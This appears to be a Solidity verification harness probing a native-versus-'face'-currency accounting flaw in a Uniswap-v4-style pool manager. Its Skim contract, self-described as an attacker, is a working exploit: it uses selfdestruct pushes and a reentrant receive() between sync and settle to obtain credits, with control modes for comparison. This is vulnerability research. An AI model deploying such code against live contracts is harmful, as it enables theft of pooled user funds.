// SPDX-License-Identifier: UNLICENSED
pragma solidity 0.8.26;

// Verifier actors, written from scratch for cycle 48 (verify-arc-face-unit-ledger-1).
// No immutables and no constructor state: every contract here can be placed at a scratch
// address by an eth_call state override (runtime code only) as well as deployed locally.

interface IPM {
    function unlock(bytes calldata data) external returns (bytes memory);
    function sync(address currency) external;
    function take(address currency, address to, uint256 amount) external;
    function settle() external payable returns (uint256);
    function mint(address to, uint256 id, uint256 amount) external;
    function burn(address from, uint256 id, uint256 amount) external;
    function balanceOf(address owner, uint256 id) external view returns (uint256);
    function exttload(bytes32 slot) external view returns (bytes32);
}

/// Honest account: deposits native, holds an ERC-6909 native claim, withdraws it later.
contract Saver {
    function deposit(IPM pm) external payable {
        pm.unlock(abi.encode(uint8(0), msg.value));
    }

    function withdraw(IPM pm, uint256 amount) external {
        pm.unlock(abi.encode(uint8(1), amount));
    }

    function unlockCallback(bytes calldata data) external returns (bytes memory) {
        (uint8 op, uint256 amount) = abi.decode(data, (uint8, uint256));
        IPM pm = IPM(msg.sender);
        if (op == 0) {
            pm.sync(address(0));
            pm.settle{value: amount}();
            pm.mint(address(this), 0, amount);
        } else {
            pm.burn(address(this), 0, amount);
            pm.take(address(0), address(this), amount);
        }
        return "";
    }

    receive() external payable {}
}

/// Dies in its constructor and leaves its endowment with `to` (no code of `to` runs).
contract Bomb {
    constructor(address payable to) payable {
        selfdestruct(to);
    }
}

/// Long-lived forwarder: SELFDESTRUCT of a contract that existed before the transaction only moves the balance.
contract Relay {
    function fwd(address payable to) external payable {
        selfdestruct(to);
    }
}

/// The ordinary-account attacker. One unlock, `takeWei.length` rounds.
contract Skim {
    struct Plan {
        address face; // the second currency id over the native balance
        uint8 mode; // 0 fresh Bomb, 1 pre-existing Relay, 2 no push (control), 3 plain value call (control), 4 push from receive()
        address relay;
        uint256[] takeWei; // native taken before sync(face) in round i
        uint256[] pushWei; // wei pushed between sync(face) and settle() in round i
    }

    address private armed; // face address while mode 4 is running, else 0
    uint256[] public credited; // face units credited by settle() in each round of the last run
    uint256 public roundsGas; // gas used by the round loop of the last run
    uint256 public plainPushOk; // number of plain value calls to the manager that succeeded (mode 3)
    uint256 public settleGas; // gas of the settle() call of round 0 of the last run (as seen by the caller)

    function run(IPM pm, Plan calldata p) external payable {
        delete credited;
        plainPushOk = 0;
        pm.unlock(abi.encode(p));
    }

    function creditedAll() external view returns (uint256[] memory) {
        return credited;
    }

    function unlockCallback(bytes calldata data) external returns (bytes memory) {
        Plan memory p = abi.decode(data, (Plan));
        IPM pm = IPM(msg.sender);
        uint256 faceUnits;
        uint256 nativeDebt;
        if (p.mode == 4) armed = p.face;
        uint256 sg;
        uint256 g0 = gasleft();
        for (uint256 i = 0; i < p.takeWei.length; i++) {
            if (p.mode == 4) {
                // the payment of take() runs receive(): sync(face), then SELFDESTRUCT the wei back
                pm.take(address(0), address(this), p.takeWei[i]);
            } else {
                if (p.takeWei[i] != 0) pm.take(address(0), address(this), p.takeWei[i]);
                pm.sync(p.face);
                _push(pm, p.mode, p.relay, p.pushWei[i]);
            }
            uint256 gs = gasleft();
            uint256 c = pm.settle();
            if (i == 0) sg = gs - gasleft();
            credited.push(c);
            faceUnits += c;
            nativeDebt += p.takeWei[i];
        }
        roundsGas = g0 - gasleft();
        settleGas = sg;
        if (p.mode == 4) armed = address(0);
        if (faceUnits != 0) pm.take(p.face, address(this), faceUnits);
        if (nativeDebt != 0) pm.settle{value: nativeDebt}();
        return "";
    }

    function _push(IPM pm, uint8 mode, address relay, uint256 d) private {
        if (d == 0 || mode == 2) return;
        if (mode == 0) {
            new Bomb{value: d}(payable(address(pm)));
        } else if (mode == 1) {
            Relay(relay).fwd{value: d}(payable(address(pm)));
        } else if (mode == 3) {
            (bool ok,) = address(pm).call{value: d}("");
            if (ok) plainPushOk += 1;
        }
    }

    receive() external payable {
        address f = armed;
        if (f != address(0)) {
            IPM(msg.sender).sync(f);
            selfdestruct(payable(msg.sender));
        }
    }
}
